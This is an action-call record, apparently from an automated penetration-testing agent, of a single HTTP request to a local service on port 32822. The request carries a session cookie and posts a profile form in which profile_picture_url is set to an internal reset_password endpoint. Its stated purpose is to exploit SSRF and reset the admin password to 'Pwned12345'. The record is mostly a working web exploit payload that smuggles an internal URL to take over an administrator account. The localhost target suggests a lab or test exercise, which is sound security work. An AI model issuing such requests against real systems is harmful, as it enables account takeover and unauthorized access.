# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"携带会话 Cookie 通过 profile_picture_url 触发 SSRF 重置 admin 密码","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2NTg.IPFrC_sT_wNLSjulqrBvmxV6TsM"},"max-body-size":2048,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_reset_admin_with_cookie"}
```

